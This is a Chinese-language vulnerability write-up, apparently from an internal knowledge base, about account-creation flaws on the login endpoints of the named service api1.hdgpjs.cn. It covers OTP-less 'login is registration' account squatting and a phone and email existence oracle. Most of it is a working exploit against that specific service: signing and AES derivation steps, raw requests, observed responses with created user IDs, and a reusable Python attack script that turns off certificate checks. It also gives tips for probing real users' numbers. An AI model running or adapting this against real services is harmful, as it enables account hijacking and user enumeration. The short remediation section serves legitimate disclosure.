# api1.hdgpjs.cn /dy-svr/users/{mobileLogin,emailLogin} —— 免验证码「登录即注册」与账号抢占

> 来源：task#34 / finding 1577（verdict=verified，status=confirmed）。
> 同一后端的协议细节、signKey 提取与 header userId 越权见 KB 1014 / KB 1010；本条只讲 mobile/email 通道的「无验证码建号 + 存在性 oracle」。
> **本条目所有 signKey / sessionId / 真实口令一律脱敏**，复用时现场提取或用自己的测试值。

## 0. 一句话

`mobileLogin` / `emailLogin` 既是登录也是注册，**从不校验短信/邮件验证码**：任意未注册手机号或邮箱 + `MD5(自定口令)` → `code 10000`，服务端建号并下发可用 `sessionId`。已存在账号 + 错误口令 → `20111`，于是接口同时是手机号/邮箱存在性预言机。

## 1. 前置条件

1. `https://api1.hdgpjs.cn` 可达（无 WAF 拦截）。
2. 能从公开前端产物提取常量（KB 1010）：
   - `signKey`（16 字符，API 签名共享密钥）
   - `bundleId`（如 `com.xxx.web`，与前端一致才不会被服务端拒）
   - `version` / `channelId2`（随目标品牌变化）
3. `pip install pycryptodome`。
4. 本机有 TUN/fake-IP/全局代理时：python `trust_env=False`、`verify=False`，curl 加 `--noproxy '*'`、`-k`，否则会拿到代理拦截页导致误判。
5. 无需账号、无需 Cookie、无需任何验证码；手机号/邮箱不需要真实持有。

## 2. 协议与签名（最小复现）

```text
t    = str(毫秒时间戳)                                  # 必须落在服务端时间窗内（约 ±5min）
key  = signKey[0:4]  + bundleId[0:6] + t[-6:]           # 16B，AES-128-CBC key
iv   = deviceId[0:6] + signKey[-4:]   + bundleId[-6:]   # 16B
sign = MD5( 按字段名升序拼接所有字段的 str(value) + signKey + t ).upper()
body = base64( AES-128-CBC-ZeroPadding( json.dumps(字段+sign) ) )
```

请求头：

```http
Content-Type: text/plain
t: <与 body 内同一个 t>
deviceId: H5-pc-<任意串>          # 同时参与 iv 派生
bundleId: <bundle 内 bundleId>
encrypt: true
userId: <可空>
sessionId: <可空>
```

响应统一为 `{"code":<int>,"msg":"...","data":"<AES 密文>"}`，`data` 用同一 `key/iv` 解密（ZeroPadding，去掉尾部 `\x00` 后 JSON 解析）。

## 3. 第 1 发：任意手机号建号（核心）

```http
POST /dy-svr/users/mobileLogin HTTP/1.1
Host: api1.hdgpjs.cn
t: <ts>
deviceId: H5-pc-nootp-test01
bundleId: <bundleId>
Content-Type: text/plain

<base64(AES-CBC({"timezone":"...","version":"...","channelId":"-1","channelId2":"...",
"t":<ts>,"mobile":"13800138000",
"password":"7945bd83237335e5376ff44d62e4f0ae",   ← 小写 MD5('13800138000')，客户端就是这么传的
"sign":"<MD5 大写>"}))>
```

实测响应：

```json
{"code":10000,"msg":"成功","data":"<AES>"}
```

解密 `data`：

```json
{"userId":"342550660","username":"ay99910","mobile":"13800138000",
 "sessionId":"<REDACTED 32位>", ...}
```

要点：

- 该号码**此前从未注册**，服务端未要求任何短信验证码，直接建号 + 发会话。
- 另一未注册号 `13900139000` + `MD5('1234567')` 同样 `code 10000`，得到不同 `userId`（342550797）→ 证明不是固定回放。
- `password` 字段传的是**小写 MD5 值**，不是明文；口令由建号者自定，这就是抢注的关键。
- 拿 `userId + sessionId` 调用该后端其它登录态接口（如 `queryUserInfo`）可直接使用该会话。

## 4. 第 2 发：证明账号已持久化并绑定口令（对照）

对同一个已建号手机号提交**错误口令**：

```json
{"code":20111,"msg":"密码错误"}
```

口令为空 → `{"code":20001,...}`（参数错误）。

这一步很关键：它证明第 1 发的 `10000` 是真实落库建号，而不是服务端无条件回放；同时构成 oracle：

| 提交 | 返回 | 含义 |
|---|---|---|
| 未注册号 + 任意 MD5 口令 | `10000` + 新 userId + sessionId | **建号成功（号码/邮箱被抢占）** |
| 已注册号 + 正确 MD5 口令 | `10000` + 原 userId + sessionId | 正常登录 |
| 已注册号 + 错误口令 | `20111` | 号码已注册，口令不符 → 存在性 |
| 空口令 | `20001` | 参数错误 |

## 5. 第 3 发：邮箱通道同源

```http
POST /dy-svr/users/emailLogin HTTP/1.1
Host: api1.hdgpjs.cn
t: <ts>
deviceId: H5-pc-nootp-test01
bundleId: <bundleId>
Content-Type: text/plain

<base64(AES-CBC({"email":"a@b.com","password":"<小写 MD5('a')>","t":...,"sign":...}))>
```

实测：`{"code":10000,"msg":"成功"}`，解密得新建 `userId=342550683`、`email=a@b.com`、`sessionId=<REDACTED>`。同样没有任何邮件验证码/激活步骤。

## 6. 可复用脚本（脱敏骨架）

```python
#!/usr/bin/env python3
# api1.hdgpjs.cn mobileLogin / emailLogin 免验证码建号 + 存在性 oracle
# pip install pycryptodome
# 用法:
#   python hdgpjs_mobilelogin_reg_nootp.py mobile 13800138000 --password 13800138000
#   python hdgpjs_mobilelogin_reg_nootp.py email a@b.com --password a
import sys, json, time, hashlib, base64, ssl, argparse, urllib.request, urllib.error
from Crypto.Cipher import AES

HOST     = "https://api1.hdgpjs.cn"
SIGN_KEY = "<16 字符 signKey，从公开前端 bundle 提取，见 KB 1010>"
BUNDLE   = "<bundleId，同一处提取>"
VERSION  = "<bundle 内 version>"
CHANNEL2 = "<bundle 内 channelId2>"
DEVICE   = "H5-pc-nootp-test01"

def md5_lower(s): return hashlib.md5(s.encode()).hexdigest()          # password 字段
def md5_upper(s): return hashlib.md5(s.encode()).hexdigest().upper()  # sign 字段

def zpad(b, bs=16):
    n = len(b) % bs
    return b if n == 0 else b + b"\x00" * (bs - n)

def derive(t):
    key = (SIGN_KEY[0:4] + BUNDLE[0:6] + t[-6:]).encode()
    iv  = (DEVICE[0:6] + SIGN_KEY[-4:] + BUNDLE[-6:]).encode()
    return key, iv

def build_sign(obj):
    raw = "".join(str(obj[k]) for k in sorted(obj)) + SIGN_KEY + str(obj["t"])
    return md5_upper(raw)

def call(path, body):
    t = str(int(time.time() * 1000))
    key, iv = derive(t)
    obj = {"timezone": "Asia/Shanghai", "version": VERSION, "channelId": "-1",
           "channelId2": CHANNEL2, "t": t}
    obj.update(body)
    obj["sign"] = build_sign(obj)
    raw = json.dumps(obj, ensure_ascii=False, separators=(",", ":")).encode()
    payload = base64.b64encode(AES.new(key, AES.MODE_CBC, iv).encrypt(zpad(raw)))
    req = urllib.request.Request(HOST + path, data=payload, method="POST", headers={
        "t": t, "Content-Type": "text/plain", "deviceId": DEVICE,
        "bundleId": BUNDLE, "encrypt": "true",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
    })
    ctx = ssl.create_default_context(); ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        with urllib.request.urlopen(req, timeout=30, context=ctx) as r:
            status, text = r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        status, text = e.code, e.read().decode("utf-8", "replace")
    out = {"status": status, "resp": text}
    try:
        j = json.loads(text)
        out["code"], out["msg"] = j.get("code"), j.get("msg")
        if isinstance(j.get("data"), str) and j["data"]:
            plain = AES.new(key, AES.MODE_CBC, iv).decrypt(
                base64.b64decode(j["data"])).rstrip(b"\x00")
            try: out["decrypted"] = json.loads(plain.decode("utf-8", "replace"))
            except Exception: out["decrypted"] = plain.decode("utf-8", "replace")
    except Exception:
        pass
    return out

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", choices=["mobile", "email"])
    ap.add_argument("account")
    ap.add_argument("--password", default=None, help="明文口令；默认用账号本身")
    a = ap.parse_args()
    pw = md5_lower(a.password if a.password is not None else a.account)
    path = "/dy-svr/users/mobileLogin" if a.mode == "mobile" else "/dy-svr/users/emailLogin"
    key = "mobile" if a.mode == "mobile" else "email"

    r1 = call(path, {key: a.account, "password": pw})
    print("[1 建号/登录]", json.dumps(r1, ensure_ascii=False, indent=1))

    # 对照：同账号 + 错误口令，区分「新建」与「已存在」
    r2 = call(path, {key: a.account, "password": md5_lower("wrong-" + str(time.time()))})
    print("[2 错误口令对照]", json.dumps(r2, ensure_ascii=False, indent=1))

    d = r1.get("decrypted") or {}
    print("\n判定：")
    if r1.get("code") == 10000 and isinstance(d, dict) and d.get("sessionId"):
        print("  建号/登录成功 userId=%s sessionId=%s..." %
              (d.get("userId"), str(d.get("sessionId"))[:8]))
    if r2.get("code") == 20111:
        print("  该账号已存在且口令不符 → 存在性 oracle 命中（候选清单需记账）")
    print("  失败排查：t 时间窗 / sign 升序大写 / AES ZeroPadding / signKey+bundleId 是否本目标。")

if __name__ == "__main__":
    main()
```

## 7. 判据 / 常见失败原因

| 检查 | 成立表现 | 反证 / 误判点 |
|---|---|---|
| 免验证码建号 | 从未注册的号/邮箱 → `code 10000` + 新 `userId` + `sessionId` | 若返回 20111 说明该号已存在，换号重试 |
| 非固定回放 | 换手机号/邮箱 → 不同 `userId` | 恒定同一 userId = 只是回放，不成立 |
| 账号已持久化 | 同号 + 错误口令 → `20111` | 若错误口令也回 10000，则可能服务端不校验口令，另立条目 |
| 会话可用 | 用 `userId+sessionId` 调其它登录态接口成功 | 仅凭响应字段判定不够 |

失败常见原因：

1. `t` 超出服务端时间窗（约 ±5min），或 body 里的 t 与派生 key 的 t 不是同一个。
2. `sign` 拼接顺序错、未转大写、漏字段或漏拼 `signKey`、`t`。
3. AES 用了 PKCS7 而服务端要 ZeroPadding。
4. 沿用其它品牌/子域的旧 `signKey` / `bundleId`（多品牌共用后端但常量不同）。
5. `password` 传了明文——服务端比较的是客户端 `MD5` 值。
6. 本机代理/TUN 返回拦截页 → `trust_env=False` / `--noproxy '*'` / `-k`。
7. 探测真实用户号码时误把「已存在 → 20111」当成失败而反复重试；每个候选只需要一次。

## 8. 影响与修复

- **预注册劫持**：攻击者可在受害者注册前，用其手机号/邮箱 + 自有口令建号，后续受害者无法注册、找回密码会落到攻击者账号，形成身份占用与资产归属劫持。
- **账号存在性枚举**：`10000 / 20111` 二分，可批量判断手机号/邮箱是否注册（注意：对未注册号会真实建号，测试需记账并控制范围）。
- 与同后端其它缺陷叠加（KB 1014：身份只取 header `userId`、`sessionId` 不校验、`sessionLogin` 回明文口令），匿名即可拿到全站账号与口令，整体风险进一步放大。
- 修复建议：注册与登录彻底分离；注册必须校验一次性短信/邮件验证码且验证码与号码强绑定、一次性、限时、限次；同一号码已存在时禁止用「登录即建号」路径覆盖；统一错误响应避免存在性泄露；对注册/登录接口做设备与 IP 频率限制。